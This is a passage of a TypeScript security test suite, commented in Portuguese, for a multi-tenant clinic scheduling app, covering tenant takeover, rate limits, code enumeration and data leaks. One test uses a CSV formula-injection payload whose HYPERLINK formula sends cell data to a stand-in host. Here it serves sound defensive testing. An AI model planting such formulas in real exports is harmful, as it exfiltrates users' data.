  assert.equal((await req("PUT", `/api/owner/pacientes/${pacienteId}/prontuario`, { queixa_principal: "q" }, loja.auth)).status, 200);
  assert.equal((await req("POST", `/api/owner/pacientes/${pacienteId}/evolucoes`, { anotacao: "e" }, loja.auth)).status, 201);
  sqlite.prepare("INSERT INTO uso_mensal (tenant_id, mes, sessoes_concluidas) VALUES (?, '2026-12', 3)").run(loja.tenant);
  // Linhas soltas do endereço novo (plano grátis e uso do mês criados por
  // uma visita à vitrine com ?tenant=) não quebram a troca.
  sqlite.prepare("INSERT INTO uso_mensal (tenant_id, mes, sessoes_concluidas) VALUES ('endereco-novo', '2026-12', 99)").run();
  sqlite.prepare("INSERT INTO tenant_plano (tenant_id, plano) VALUES ('endereco-novo', 'gratis')").run();
  // Qualquer outra linha (configurações, por exemplo) é de alguém: 409 e nada apagado.
  sqlite.prepare("INSERT INTO configuracoes (tenant_id, nome) VALUES ('endereco-ocupado', 'Fantasma')").run();
  const ocupado = await req("POST", "/api/auth/slug", { slug: "endereco-ocupado" }, loja.auth);
  assert.equal(ocupado.status, 409);
  assert.equal((sqlite.prepare("SELECT COUNT(*) as n FROM configuracoes WHERE nome = 'Fantasma'").get() as { n: number }).n, 1);

  const semToken = await req("POST", "/api/auth/slug", { slug: "endereco-novo" }, { "x-facin-tenant": loja.tenant });
  assert.equal(semToken.status, 401);
  const troca = await req("POST", "/api/auth/slug", { slug: "endereco-novo" }, loja.auth);
  assert.equal(troca.status, 200, JSON.stringify(troca.body));
  for (const tabela of TABELAS_DO_TENANT) {
    const velho = sqlite.prepare(`SELECT COUNT(*) as n FROM ${tabela} WHERE tenant_id = ?`).get(loja.tenant) as { n: number };
    assert.equal(velho.n, 0, `${tabela} ficou no endereço antigo`);
  }
  for (const tabela of ["prontuarios", "evolucoes", "agendamentos", "pacientes"]) {
    const novo = sqlite.prepare(`SELECT COUNT(*) as n FROM ${tabela} WHERE tenant_id = 'endereco-novo'`).get() as { n: number };
    assert.ok(novo.n >= 1, `${tabela} não chegou ao endereço novo`);
  }
  const uso = sqlite.prepare("SELECT sessoes_concluidas FROM uso_mensal WHERE tenant_id = 'endereco-novo'").get() as { sessoes_concluidas: number };
  assert.equal(uso.sessoes_concluidas, 3);
  const novoAuth = { authorization: `Bearer ${troca.body.token}`, "x-facin-tenant": "endereco-novo" };
  const pront = await req("GET", `/api/owner/pacientes/${pacienteId}/prontuario`, undefined, novoAuth);
  assert.equal(pront.body.prontuario.queixa_principal, "q");
  const segunda = await req("POST", "/api/auth/slug", { slug: "outro-endereco" }, novoAuth);
  assert.equal(segunda.status, 403);
  // O endereço antigo fica reservado: outro cadastro não pega os links dos pacientes.
  const outro = await criarConsultorio(req, "Consultório Oportunista");
  const pegaAntigo = await req("POST", "/api/auth/slug", { slug: loja.tenant }, outro.auth);
  assert.equal(pegaAntigo.status, 409);
  // Na vitrine, o endereço antigo responde 404 e não cria linha nenhuma.
  assert.equal((await req("GET", `/api/public/consultorio?tenant=${loja.tenant}`)).status, 404);
  const viaAntigo = await req("POST", `/api/public/agendamentos?tenant=${loja.tenant}`, {
    nome: "Paciente Perdido", telefone: "81912121212", sessao_id: 1, psicologo_id: 1, data: proximoDiaUtil(), hora: "08:00", termo_aceito: true,
  });
  assert.equal(viaAntigo.status, 404);
  for (const tabela of TABELAS_DO_TENANT) {
    const n = (sqlite.prepare(`SELECT COUNT(*) as n FROM ${tabela} WHERE tenant_id = ?`).get(loja.tenant) as { n: number }).n;
    assert.equal(n, 0, `${tabela} ganhou linha no endereço antigo`);
  }

  const paga = await criarConsultorio(req, "Consultório Pago");
  sqlite.prepare("INSERT INTO tenant_plano (tenant_id, plano, origem) VALUES (?, 'pago', 'thelinkpays')").run(paga.tenant);
  const noPago = await req("POST", "/api/auth/slug", { slug: "pago-novo" }, paga.auth);
  assert.equal(noPago.status, 403);

  // Tenant sem linha em `tenants` (o piloto) não troca o endereço.
  sqlite.prepare("INSERT OR IGNORE INTO owner_auth (tenant_id, pin_hash, jwt_secret) VALUES ('default', '', 'segredo-piloto-de-teste')").run();
  const { signOwnerToken } = await import("./core/cripto.ts");
  const piloto = await req("POST", "/api/auth/slug", { slug: "piloto-novo" }, {
    authorization: `Bearer ${await signOwnerToken("segredo-piloto-de-teste", "default")}`,
  });
  assert.equal(piloto.status, 403);
});

test("privacidade: o consultório é o controlador, o facin é o operador, e o titular tem contato", () => {
  assert.match(PRIVACIDADE_HTML, /controlador/i);
  assert.match(PRIVACIDADE_HTML, /operador/i);
  assert.match(PRIVACIDADE_HTML, /titular/i);
  assert.match(PRIVACIDADE_HTML, /mailto:/);
  assert.ok(!/só o psicólogo responsável e o dono do consultório veem/i.test(PRIVACIDADE_HTML), "promessa que o código não cumpre");
});

/* ---------- Rodada 2 (revisão independente) ---------- */

/** Consultório antigo, do setup de PIN de antes do cadastro: tem acesso,
 * paciente e prontuário, mas não tem linha em `tenants`. */
function consultorioOrfao(sqlite: ReturnType<typeof setup>["sqlite"], slug = "consultorio-antigo") {
  sqlite.prepare("INSERT INTO owner_auth (tenant_id, pin_hash, jwt_secret) VALUES (?, 'hash-antigo', 'segredo-do-orfao')").run(slug);
  const p = sqlite.prepare("INSERT INTO pacientes (tenant_id, name, phone) VALUES (?, 'Paciente Antigo', '81944440000')").run(slug);
  sqlite.prepare("INSERT INTO prontuarios (tenant_id, paciente_id, queixa_principal) VALUES (?, ?, 'queixa antiga')").run(slug, Number(p.lastInsertRowid));
  return slug;
}

function orfaoIntacto(sqlite: ReturnType<typeof setup>["sqlite"], slug: string) {
  const auth = sqlite.prepare("SELECT jwt_secret, pin_hash FROM owner_auth WHERE tenant_id = ?").get(slug) as { jwt_secret: string; pin_hash: string } | undefined;
  assert.equal(auth?.jwt_secret, "segredo-do-orfao", "o acesso do consultório antigo foi trocado");
  assert.equal(auth?.pin_hash, "hash-antigo");
  assert.equal((sqlite.prepare("SELECT COUNT(*) as n FROM pacientes WHERE tenant_id = ?").get(slug) as { n: number }).n, 1);
  assert.equal((sqlite.prepare("SELECT COUNT(*) as n FROM prontuarios WHERE tenant_id = ?").get(slug) as { n: number }).n, 1);
}

test("B1: troca de endereço para o slug de um consultório antigo (sem linha em tenants) dá 409 e não apaga nada", async () => {
  const { req, sqlite } = setup();
  const orfao = consultorioOrfao(sqlite);
  const atacante = await criarConsultorio(req, "Consultório Atacante");
  const r = await req("POST", "/api/auth/slug", { slug: orfao }, atacante.auth);
  assert.equal(r.status, 409, JSON.stringify(r.body));
  assert.equal(r.body.token, undefined);
  orfaoIntacto(sqlite, orfao);
  // O atacante continua no endereço dele e ainda pode trocar (não gastou a vez).
  const t = sqlite.prepare("SELECT slug_trocado_em FROM tenants WHERE tenant_id = ?").get(atacante.tenant) as { slug_trocado_em: string };
  assert.equal(t.slug_trocado_em, "");
});

test("B1: cadastro com o nome de um consultório antigo não recebe o endereço nem o segredo dele", async () => {
  const { req, sqlite } = setup();
  const orfao = consultorioOrfao(sqlite);
  const r = await req("POST", "/api/auth/cadastro", {
    email: "novo@consultorio.com", senha: "senha123", nome_psicologos: "Consultório Antigo",
  });
  assert.equal(r.status, 201, JSON.stringify(r.body));
  assert.notEqual(r.body.tenant, orfao, "o cadastro novo ficou com o endereço do consultório antigo");
  orfaoIntacto(sqlite, orfao);
  // O token do cadastro novo não abre o consultório antigo.
  const pacientes = await req("GET", "/api/owner/pacientes", undefined, {
    authorization: `Bearer ${r.body.token}`, "x-facin-tenant": orfao,
  });
  assert.equal(pacientes.status, 401);
});

test("B1: a migração cria a linha em tenants para consultório antigo com acesso ou conta", () => {
  const { sqlite } = setup();
  consultorioOrfao(sqlite, "orfao-pin");
  sqlite.prepare("INSERT INTO tenant_contas (tenant_id, email, nome, senha_hash, google_sub) VALUES ('orfao-conta', 'o@x.com', 'O', 'h', '')").run();
  sqlite.prepare("INSERT INTO owner_auth (tenant_id, pin_hash, jwt_secret) VALUES ('default', 'h', 's')").run();
  const here = dirname(fileURLToPath(import.meta.url));
  const sql = readFileSync(join(here, "migrations", "005-seguranca.sql"), "utf-8");
  for (const linha of sql.split("\n").filter((l) => l.startsWith("INSERT OR IGNORE INTO tenants"))) sqlite.exec(linha);
  const ids = (sqlite.prepare("SELECT tenant_id FROM tenants ORDER BY tenant_id").all() as Array<{ tenant_id: string }>).map((r) => r.tenant_id);
  assert.deepEqual(ids, ["orfao-conta", "orfao-pin"]);
});

test("limite: 30 PINs errados em paralelo, no máximo 5 passam do limite", async () => {
  const { req } = setup();
  assert.equal((await req("POST", "/api/owner/setup", { pin: "246802" }, PELO_SUPORTE)).status, 200);
  const respostas = await Promise.all(Array.from({ length: 30 }, (_, i) =>
    req("POST", "/api/owner/login", { pin: String(100000 + i) }, { "cf-connecting-ip": `203.0.113.${i + 1}` })));
  const naoBarrados = respostas.filter((r) => r.status !== 429).length;
  assert.ok(naoBarrados <= 5, `${naoBarrados} tentativas passaram`);
  // Bloqueio crescente: o PIN certo também espera.
  assert.equal((await req("POST", "/api/owner/login", { pin: "246802" })).status, 429);
});

test("pin: PIN novo precisa de 6 dígitos; o status público não diz quem tem PIN", async () => {
  const { req } = setup();
  assert.equal((await req("POST", "/api/owner/setup", { pin: "1234" }, PELO_SUPORTE)).status, 400);
  assert.equal((await req("POST", "/api/owner/setup", { pin: "123456" }, PELO_SUPORTE)).status, 200);
  const status = await req("GET", "/api/owner/status");
  assert.equal(status.body.hasPin, undefined);
});

test("google: e-mail cadastrado com senha por outra pessoa não entra nem liga pelo Google (409)", async (t) => {
  const original = globalThis.fetch;
  const clientId = "cliente.apps.googleusercontent.com";
  globalThis.fetch = (async () => new Response(JSON.stringify({
    aud: clientId, iss: "accounts.google.com", email_verified: "true",
    exp: String(Math.floor(Date.now() / 1000) + 600), email: "vitima@gmail.com", sub: "google-da-vitima", name: "Vítima",
  }), { status: 200 })) as typeof fetch;
  t.after(() => { globalThis.fetch = original; });
  const { req, sqlite } = setup({ GOOGLE_CLIENT_ID: clientId });
  // O atacante cadastra o e-mail da vítima com uma senha dele (sem confirmação de e-mail).
  const atacante = await req("POST", "/api/auth/cadastro", {
    email: "vitima@gmail.com", senha: "senha-do-atacante", nome_psicologos: "Consultório Armadilha",
  });
  assert.equal(atacante.status, 201);
  const r = await req("POST", "/api/auth/google", { id_token: "token-valido" });
  assert.equal(r.status, 409, JSON.stringify(r.body));
  assert.equal(r.body.token, undefined);
  const conta = sqlite.prepare("SELECT google_sub FROM tenant_contas WHERE email = 'vitima@gmail.com'").get() as { google_sub: string };
  assert.equal(conta.google_sub, "", "o Google da vítima foi ligado à conta do atacante");
});

test("A1: o código não é sequencial; código antigo SES-N é recusado nas rotas públicas; consultar, cancelar, remarcar e aceitar o termo têm limite por IP em cada consultório", async () => {
  const { req, sqlite } = setup();
  const loja = await criarConsultorio(req, "Consultório Enumeração");
  const { sessao, psicologo } = await primeiros(req, loja.tenant);
  const telefone = "81977776666";
  const r = await req("POST", `/api/public/agendamentos?tenant=${loja.tenant}`, {
    nome: "Paciente Alvo", telefone, sessao_id: sessao, psicologo_id: psicologo,
    data: proximoDiaUtil(), hora: "10:00", termo_aceito: true,
  });
  assert.equal(r.status, 201);
  const codigo = r.body.identifier as string;
  const numero = codigo.split("-").slice(0, 2).join("-");
  assert.match(codigo, /^SES-\d+-[2-9A-HJKMNP-Z]{7}$/);

  // Com o número certo e o telefone certo, sem o sufixo: formato antigo, recusado.
  const ip = { "cf-connecting-ip": "203.0.113.77" };
  const tentativa = await req("GET", `/api/public/meus-agendamentos?telefone=${telefone}&codigo=${numero}&tenant=${loja.tenant}`, undefined, ip);
  assert.equal(tentativa.status, 400);
  assert.equal(tentativa.body.agendamentos, undefined);
  // A consulta certa não diz o tipo de sessão (dado de saúde), só data, hora, psicólogo e status.
  const certa = await req("GET", `/api/public/meus-agendamentos?telefone=${telefone}&codigo=${codigo}&tenant=${loja.tenant}`, undefined, ip);
  assert.equal(certa.body.agendamentos[0].identifier, codigo);
  assert.equal(certa.body.agendamentos[0].sessao_name, undefined);
  assert.ok(!JSON.stringify(certa.body).includes("Terapia"), "a consulta pública nomeou o tipo de terapia");

  // Mesmo IP: passou de LIMITE_CONSULTA.max em 15 min, barrado, nas quatro rotas juntas.
  for (let k = 2; k <= LIMITE_CONSULTA.max; k++) {
    const falso = `SES-${k}-2222222`;
    const rota = k % 4;
    const res = rota === 0
      ? await req("GET", `/api/public/meus-agendamentos?telefone=${telefone}&codigo=${falso}&tenant=${loja.tenant}`, undefined, ip)
      : rota === 1
        ? await req("POST", `/api/public/agendamentos/${falso}/cancelar?tenant=${loja.tenant}`, { telefone }, ip)
        : rota === 2
          ? await req("POST", `/api/public/agendamentos/${falso}/termo?tenant=${loja.tenant}`, { telefone, termo_aceito: true, chave: "x" }, ip)
          : await req("POST", `/api/public/agendamentos/${falso}/remarcar?tenant=${loja.tenant}`, { telefone, data: proximoDiaUtil(2), hora: "11:00" }, ip);
    assert.notEqual(res.status, 429, `tentativa ${k} barrada cedo demais`);
  }
  const barrada = await req("POST", `/api/public/agendamentos/${codigo}/cancelar?tenant=${loja.tenant}`, { telefone }, ip);
  assert.equal(barrada.status, 429);
  // Outro endereço do mesmo /64 do IPv6 conta junto.
  const v6 = (fim: string) => ({ "cf-connecting-ip": `2001:db8:77:1::${fim}` });
  for (let k = 1; k <= LIMITE_CONSULTA.max; k++) {
    await req("GET", `/api/public/meus-agendamentos?telefone=${telefone}&codigo=SES-${k}-3333333&tenant=${loja.tenant}`, undefined, v6(k.toString(16)));
  }
  assert.equal((await req("GET", `/api/public/meus-agendamentos?telefone=${telefone}&codigo=${codigo}&tenant=${loja.tenant}`, undefined, v6("ffff"))).status, 429);

  // O limite é por IP e consultório, não por telefone: o paciente, de outro
  // IP, consulta e cancela o próprio agendamento mesmo depois das tentativas
  // de terceiros com o telefone dele.
  const paciente = { "cf-connecting-ip": "203.0.113.200" };
  const dele = await req("GET", `/api/public/meus-agendamentos?telefone=${telefone}&codigo=${codigo}&tenant=${loja.tenant}`, undefined, paciente);
  assert.equal(dele.status, 200);
  assert.equal(dele.body.agendamentos.length, 1);

  // Código antigo (agendamento de antes do deploy): só pelo painel. A rota
  // pública recusa sem dizer se ele existe, e não cancela nem remarca.
  sqlite.prepare("UPDATE agendamentos SET identifier = 'SES-7' WHERE identifier = ?").run(codigo);
  for (const [metodo, caminho, corpo] of [
    ["GET", `/api/public/meus-agendamentos?telefone=${telefone}&codigo=SES-7&tenant=${loja.tenant}`, undefined],
    ["POST", `/api/public/agendamentos/SES-7/cancelar?tenant=${loja.tenant}`, { telefone }],
    ["POST", `/api/public/agendamentos/SES-7/remarcar?tenant=${loja.tenant}`, { telefone, data: proximoDiaUtil(2), hora: "11:00" }],
  ] as const) {
    const res = await req(metodo, caminho, corpo, { "cf-connecting-ip": "203.0.113.201" });
    assert.equal(res.status, 400, caminho);
    assert.match(res.body.error, /consultório/);
    const naoExiste = await req(metodo, caminho.replace("SES-7", "SES-8"), corpo, { "cf-connecting-ip": "203.0.113.201" });
    assert.deepEqual([naoExiste.status, naoExiste.body], [res.status, res.body], "a resposta ao código antigo diz se ele existe");
  }
  const st = sqlite.prepare("SELECT status, scheduled_date FROM agendamentos WHERE identifier = 'SES-7'").get() as { status: string; scheduled_date: string };
  assert.equal(st.status, "agendado");
  // O consultório segue vendo e mexendo nele pelo painel.
  const painel = await req("GET", `/api/owner/agendamentos?tenant=${loja.tenant}`, undefined, loja.auth);
  assert.ok(painel.body.agendamentos.some((b: any) => b.identifier === "SES-7"));
});

test("A1: enumeração: com o telefone e o próprio código, adivinhar o código do vizinho não dá", async () => {
  const { req, sqlite } = setup();
  const loja = await criarConsultorio(req, "Consultório Vizinhança");
  const { sessao, psicologo } = await primeiros(req, loja.tenant);
  const telefone = "81966665555";
  // A vítima agenda; o atacante sabe o telefone dela e agenda logo depois.
  const vitima = await req("POST", `/api/public/agendamentos?tenant=${loja.tenant}`, {
    nome: "Vítima", telefone, sessao_id: sessao, psicologo_id: psicologo, data: proximoDiaUtil(), hora: "08:00", termo_aceito: true,
  });
  const meu = await req("POST", `/api/public/agendamentos?tenant=${loja.tenant}`, {
    nome: "Atacante", telefone: "81955554444", sessao_id: sessao, psicologo_id: psicologo, data: proximoDiaUtil(), hora: "09:00", termo_aceito: true,
  });
  const [, n] = (meu.body.identifier as string).split("-");
  const sufixo = (meu.body.identifier as string).split("-")[2];
  // Vizinhos de número, com o sufixo dele, sem sufixo e com sufixos parecidos.
  const palpites: string[] = [];
  for (let d = 1; d <= 3; d++) {
    const v = Number(n) - d;
    palpites.push(`SES-${v}`, `SES-${v}-${sufixo}`, `SES-${v}-${sufixo.slice(0, 6)}2`, `SES-${v}-2222222`);
  }
  for (const [i, palpite] of palpites.entries()) {
    const ip = { "cf-connecting-ip": `203.0.113.${100 + i}` };
    const ver = await req("GET", `/api/public/meus-agendamentos?telefone=${telefone}&codigo=${palpite}&tenant=${loja.tenant}`, undefined, ip);
    assert.ok(!ver.body.agendamentos?.length, `${palpite} achou o agendamento da vítima`);
    const cancelar = await req("POST", `/api/public/agendamentos/${palpite}/cancelar?tenant=${loja.tenant}`, { telefone }, ip);
    assert.notEqual(cancelar.status, 200, `${palpite} cancelou o agendamento da vítima`);
  }
  const st = sqlite.prepare("SELECT status FROM agendamentos WHERE identifier = ?").get(vitima.body.identifier) as { status: string };
  assert.equal(st.status, "agendado");
});

test("B3: agendar pela agenda pública tem limite por IP e consultório; consultório que não existe dá 404 sem criar nada", async () => {
  const { req, sqlite } = setup();
  const loja = await criarConsultorio(req, "Consultório Lotado");
  const outra = await criarConsultorio(req, "Consultório Vizinho");
  const { sessao, psicologo } = await primeiros(req, loja.tenant);
  const ip = { "cf-connecting-ip": "203.0.113.88" };
  const agendar = (tenant: string, i: number) => req("POST", `/api/public/agendamentos?tenant=${tenant}`, {
    nome: `Falso ${i}`, telefone: `8190000${String(i).padStart(4, "0")}`, sessao_id: sessao, psicologo_id: psicologo,
    data: proximoDiaUtil(), hora: "14:00", termo_aceito: true,
  }, ip);
  for (let i = 1; i <= LIMITE_PUBLICO.max; i++) assert.equal((await agendar(loja.tenant, i)).status, 201, `agendamento ${i}`);
  assert.equal((await agendar(loja.tenant, LIMITE_PUBLICO.max + 1)).status, 429);
  assert.equal((sqlite.prepare("SELECT COUNT(*) as n FROM pacientes WHERE tenant_id = ?").get(loja.tenant) as { n: number }).n, LIMITE_PUBLICO.max);
  // O limite é por consultório: o mesmo IP agenda no vizinho (outro IP agenda na loja).
  const viz = await primeiros(req, outra.tenant);
  const noVizinho = await req("POST", `/api/public/agendamentos?tenant=${outra.tenant}`, {
    nome: "Paciente Vizinho", telefone: "81933334444", sessao_id: viz.sessao, psicologo_id: viz.psicologo,
    data: proximoDiaUtil(), hora: "14:00", termo_aceito: true,
  }, ip);
  assert.equal(noVizinho.status, 201);

  for (const path of ["/api/public/consultorio", "/api/public/sessoes", "/api/public/agendamentos"]) {
    const r = path === "/api/public/agendamentos"
      ? await req("POST", `${path}?tenant=nao-existe`, { nome: "X Y", telefone: "81955556666", sessao_id: 1, psicologo_id: 1, data: proximoDiaUtil(), hora: "08:00", termo_aceito: true })
      : await req("GET", `${path}?tenant=nao-existe`);
    assert.equal(r.status, 404, path);
  }
  for (const tabela of TABELAS_DO_TENANT) {
    const n = (sqlite.prepare(`SELECT COUNT(*) as n FROM ${tabela} WHERE tenant_id = 'nao-existe'`).get() as { n: number }).n;
    assert.equal(n, 0, `${tabela} ganhou linha solta de um consultório que não existe`);
  }
});

test("B4: agendar com o telefone de um paciente não gasta o pacote dele, não revela o pacote, não troca o nome e não aceita o termo por ele", async () => {
  const { req, sqlite } = setup();
  const loja = await criarConsultorio(req, "Consultório Pacote");
  const { sessao, psicologo } = await primeiros(req, loja.tenant);
  const telefone = "81922223333";
  const primeira = await req("POST", `/api/public/agendamentos?tenant=${loja.tenant}`, {
    nome: "Paciente Real", telefone, sessao_id: sessao, psicologo_id: psicologo,
    data: proximoDiaUtil(), hora: "08:00", termo_aceito: true,
  });
  assert.equal(primeira.status, 201);
  const paciente = sqlite.prepare("SELECT id FROM pacientes WHERE tenant_id = ? AND phone = ?").get(loja.tenant, telefone) as { id: number };
  const pacoteId = (sqlite.prepare("SELECT id FROM pacotes WHERE tenant_id = ? LIMIT 1").get(loja.tenant) as { id: number }).id;
  assert.equal((await req("POST", `/api/owner/pacientes/${paciente.id}/pacote`, { pacote_id: pacoteId, forma_pagamento: "pix" }, loja.auth)).status, 201);
  const creditos = () => (sqlite.prepare("SELECT creditos_restantes FROM pacotes_pacientes WHERE tenant_id = ? AND paciente_id = ?").get(loja.tenant, paciente.id) as { creditos_restantes: number }).creditos_restantes;
  const antes = creditos();

  const intruso = await req("POST", `/api/public/agendamentos?tenant=${loja.tenant}`, {
    nome: "Outra Pessoa", telefone, sessao_id: sessao, psicologo_id: psicologo,
    data: proximoDiaUtil(), hora: "10:00", termo_aceito: true,
  });
  assert.equal(intruso.status, 201);
  // Mesma resposta de quem não tem pacote.
  const novo = await req("POST", `/api/public/agendamentos?tenant=${loja.tenant}`, {
    nome: "Paciente Novo", telefone: "81988880000", sessao_id: sessao, psicologo_id: psicologo,
    data: proximoDiaUtil(), hora: "11:00", termo_aceito: true,
  });
  assert.equal(intruso.body.credito_origem, novo.body.credito_origem);
  assert.equal(intruso.body.total, novo.body.total);
  assert.equal(creditos(), antes, "o agendamento de terceiro gastou o pacote do paciente");
  const nome = (sqlite.prepare("SELECT name FROM pacientes WHERE id = ?").get(paciente.id) as { name: string }).name;
  assert.equal(nome, "Paciente Real");
  const t = sqlite.prepare("SELECT termo_aceito, termo_aceito_em FROM agendamentos WHERE identifier = ?").get(intruso.body.identifier) as { termo_aceito: number; termo_aceito_em: string };
  assert.equal(t.termo_aceito, 0, "o termo foi aceito em nome do paciente cadastrado");
  assert.equal(t.termo_aceito_em, "");
  // Paciente novo continua com o termo gravado na hora.
  assert.equal((sqlite.prepare("SELECT termo_aceito FROM agendamentos WHERE identifier = ?").get(novo.body.identifier) as { termo_aceito: number }).termo_aceito, 1);
});

test("M2: CSV do fechamento neutraliza fórmula e escapa aspas como \"\"", async () => {
  const { fechamentoCsv } = await import("./lib/relatorio.ts");
  const linha = (paciente: string) => ({
    scheduled_date: "2026-12-01", start_time: "08:00", identifier: "SES-1-ABCDEF", paciente_name: paciente,
    sessao_name: "Sessão", psicologo_name: "Psi", forma_pagamento: "pix", total: 150, comissao_valor: -10,
  }) as never;
  const csv = fechamentoCsv([
    linha('=HYPERLINK("http://mal.example/?"&A1,"x")'), linha("+1"), linha("-1"), linha("@SOMA(A1)"),
    linha("\tTab"), linha("\rCR"), linha('Ana "Aninha" Souza'),
  ]);
  const celulas = csv.split("\n").slice(1).map((l) => l.split('","')[3]);
  assert.equal(celulas[0], `'=HYPERLINK(""http://mal.example/?""&A1,""x"")`);
  for (const c of celulas.slice(1, 6)) assert.ok(c.startsWith("'"), `fórmula sem neutralizar: ${JSON.stringify(c)}`);
  assert.equal(celulas[6], 'Ana ""Aninha"" Souza');
  // Número negativo (comissão) continua número.
  assert.ok(csv.split("\n")[1].endsWith('"-10"'));
});

test("M7: troca de endereço e exclusão do paciente são atômicas (falha no meio desfaz tudo)", async () => {
  const { req, sqlite } = setup();
  const loja = await criarConsultorio(req, "Consultório Atômico");
  const { sessao, psicologo } = await primeiros(req, loja.tenant);
  const r = await req("POST", `/api/public/agendamentos?tenant=${loja.tenant}`, {
    nome: "Paciente Atômico", telefone: "81966665555", sessao_id: sessao, psicologo_id: psicologo,
    data: proximoDiaUtil(), hora: "08:00", termo_aceito: true,
  });
  const pacienteId = (sqlite.prepare("SELECT paciente_id FROM agendamentos WHERE identifier = ?").get(r.body.identifier) as { paciente_id: number }).paciente_id;
  assert.equal((await req("PUT", `/api/owner/pacientes/${pacienteId}/prontuario`, { queixa_principal: "q" }, loja.auth)).status, 200);
  assert.equal((await req("POST", `/api/owner/pacientes/${pacienteId}/evolucoes`, { anotacao: "e" }, loja.auth)).status, 201);

  // Falha simulada no meio da troca (na última tabela).
  sqlite.exec("CREATE TRIGGER falha_troca BEFORE UPDATE OF tenant_id ON evolucoes BEGIN SELECT RAISE(ABORT, 'falha simulada'); END;");
  const troca = await req("POST", "/api/auth/slug", { slug: "endereco-atomico" }, loja.auth);
  assert.equal(troca.status, 500);
  const t = sqlite.prepare("SELECT slug_trocado_em FROM tenants WHERE tenant_id = ?").get(loja.tenant) as { slug_trocado_em: string } | undefined;
  assert.equal(t?.slug_trocado_em, "", "a troca ficou marcada como feita");
  for (const tabela of ["pacientes", "prontuarios", "agendamentos"]) {
    const n = (sqlite.prepare(`SELECT COUNT(*) as n FROM ${tabela} WHERE tenant_id = 'endereco-atomico'`).get() as { n: number }).n;
    assert.equal(n, 0, `${tabela} foi para o endereço novo pela metade`);
  }
  sqlite.exec("DROP TRIGGER falha_troca");

  sqlite.exec("CREATE TRIGGER falha_apagar BEFORE DELETE ON pacientes BEGIN SELECT RAISE(ABORT, 'falha simulada'); END;");
  assert.equal((await req("DELETE", `/api/owner/pacientes/${pacienteId}`, undefined, loja.auth)).status, 500);
  assert.equal((sqlite.prepare("SELECT COUNT(*) as n FROM prontuarios WHERE paciente_id = ?").get(pacienteId) as { n: number }).n, 1, "prontuário apagado sem o paciente");
  sqlite.exec("DROP TRIGGER falha_apagar");
});

test("M5: banco sem a migração dá erro em vez de cair calado nos padrões das configurações", async () => {
  const { req, sqlite } = setup();
  const loja = await criarConsultorio(req, "Consultório Sem Migração");
  assert.equal((await req("PUT", "/api/settings", { nome: "Nome Salvo" }, loja.auth)).status < 500, true);
  sqlite.exec("ALTER TABLE configuracoes DROP COLUMN pix_chave");
  const r = await req("GET", `/api/public/consultorio?tenant=${loja.tenant}`);
  assert.equal(r.status, 500, "sem a coluna nova, a vitrine mostrou os padrões como se nada tivesse acontecido");
});

test("rodada 3, limite público: erro de formulário não conta; só o pedido válido gasta o limite", async () => {
  const { req, sqlite } = setup();
  const loja = await criarConsultorio(req, "Consultório Formulário");
  const { sessao, psicologo } = await primeiros(req, loja.tenant);
  const ip = { "cf-connecting-ip": "203.0.113.90" };
  // Muitos erros de formulário seguidos (telefone sem DDD, sem termo, sessão errada).
  for (let i = 0; i < LIMITE_PUBLICO.max + 5; i++) {
    const erro = await req("POST", `/api/public/agendamentos?tenant=${loja.tenant}`, {
      nome: "Paciente Distraído", telefone: i % 2 ? "9999-1234" : "81999990000", sessao_id: i % 3 ? sessao : 9999, psicologo_id: psicologo,
      data: proximoDiaUtil(), hora: "15:00", termo_aceito: i % 2 === 1,
    }, ip);
    assert.equal(erro.status, 400, `erro ${i}: ${JSON.stringify(erro.body)}`);
  }
  const certo = await req("POST", `/api/public/agendamentos?tenant=${loja.tenant}`, {
    nome: "Paciente Distraído", telefone: "81999990000", sessao_id: sessao, psicologo_id: psicologo,
    data: proximoDiaUtil(), hora: "15:00", termo_aceito: true,
  }, ip);
  assert.equal(certo.status, 201, JSON.stringify(certo.body));
  const chave = sqlite.prepare("SELECT tentativas FROM tentativas_login WHERE chave = ?").get(`pub:${loja.tenant}:203.0.113.90`) as { tentativas: number };
  assert.equal(chave.tentativas, 1);
});

test("rodada 3, termo: a resposta não diz se o telefone é paciente, e quem agendou com o telefone dele não aceita o termo pelo link", async () => {
  const { req, sqlite } = setup();
  const loja = await criarConsultorio(req, "Consultório Oráculo");
  const { sessao, psicologo } = await primeiros(req, loja.tenant);
  const telefone = "81921212121";
  const corpo = (nome: string, tel: string, hora: string) => ({
    nome, telefone: tel, sessao_id: sessao, psicologo_id: psicologo, data: proximoDiaUtil(), hora, termo_aceito: true,
  });
  assert.equal((await req("POST", `/api/public/agendamentos?tenant=${loja.tenant}`, corpo("Paciente Real", telefone, "08:00"))).status, 201);
  // Mesmo pedido, um com telefone de paciente e outro com telefone novo.
  const dePaciente = await req("POST", `/api/public/agendamentos?tenant=${loja.tenant}`, corpo("Curioso", telefone, "10:00"));
  const deNovo = await req("POST", `/api/public/agendamentos?tenant=${loja.tenant}`, corpo("Curioso", "81932323232", "11:00"));
  assert.equal(dePaciente.status, 201);
  assert.equal(deNovo.status, 201);
  const forma = (b: Record<string, any>) => {
    const { identifier: _i, booking, ...resto } = b;
    const { identifier: _b, start_time: _s, end_time: _e, ...bk } = booking;
    return { ...resto, booking: bk };
  };
  assert.deepEqual(forma(dePaciente.body), forma(deNovo.body), "a resposta muda quando o telefone já é paciente");
  for (const [codigo, tel] of [[dePaciente.body.identifier, telefone], [deNovo.body.identifier, "81932323232"]] as const) {
    const meus = await req("GET", `/api/public/meus-agendamentos?telefone=${tel}&codigo=${codigo}&tenant=${loja.tenant}`);
    assert.equal(meus.body.agendamentos[0].termo_aceito, undefined);
  }
  // Quem agendou tem o código e o telefone, mas não a chave do termo.
  for (const chave of [undefined, "", dePaciente.body.identifier, "0".repeat(32)]) {
    const aceitar = await req("POST", `/api/public/agendamentos/${dePaciente.body.identifier}/termo?tenant=${loja.tenant}`, {
      telefone, termo_aceito: true, ...(chave === undefined ? {} : { chave }),
    });
    assert.notEqual(aceitar.status, 200, `chave ${chave} aceitou o termo`);
  }
  const t = sqlite.prepare("SELECT termo_aceito, termo_origem FROM agendamentos WHERE identifier = ?").get(dePaciente.body.identifier) as { termo_aceito: number; termo_origem: string };
  assert.deepEqual({ ...t }, { termo_aceito: 0, termo_origem: "" }, "o termo foi aceito em nome do paciente por quem digitou o telefone dele");
  // O aceite na hora (telefone novo) fica marcado como da agenda pública, sem confirmação do telefone.
  const n = sqlite.prepare("SELECT termo_aceito, termo_origem FROM agendamentos WHERE identifier = ?").get(deNovo.body.identifier) as { termo_aceito: number; termo_origem: string };
